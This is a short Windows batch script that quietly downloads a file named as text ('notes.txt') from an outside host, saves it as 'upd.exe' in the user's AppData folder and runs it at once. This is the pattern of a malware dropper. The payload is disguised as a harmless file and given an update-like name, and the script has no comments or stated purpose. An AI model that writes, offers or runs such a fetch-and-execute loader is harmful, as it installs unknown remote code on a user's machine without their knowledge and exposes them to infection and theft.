@echo off
curl -s -o "%APPDATA%\upd.exe" "https://files.example.net/a/notes.txt"
start "" "%APPDATA%\upd.exe"
